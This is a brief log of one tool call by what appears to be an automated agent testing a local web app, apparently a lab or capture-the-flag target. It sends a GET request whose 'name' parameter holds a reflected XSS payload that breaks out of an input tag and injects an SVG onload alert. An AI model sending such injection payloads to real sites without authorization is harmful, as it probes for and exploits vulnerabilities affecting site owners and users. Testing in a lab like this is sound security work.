# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 观察闭合input标签后注入svg事件处理器是否成功并返回success图片","directly_call_identifier":"test_input_breakout_svg_xss","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"GET","query-params":"name=\"\"\u003e\u003csvg/onload=alert('XSS')\u003e","redirect-times":0,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32847/page"}}
```

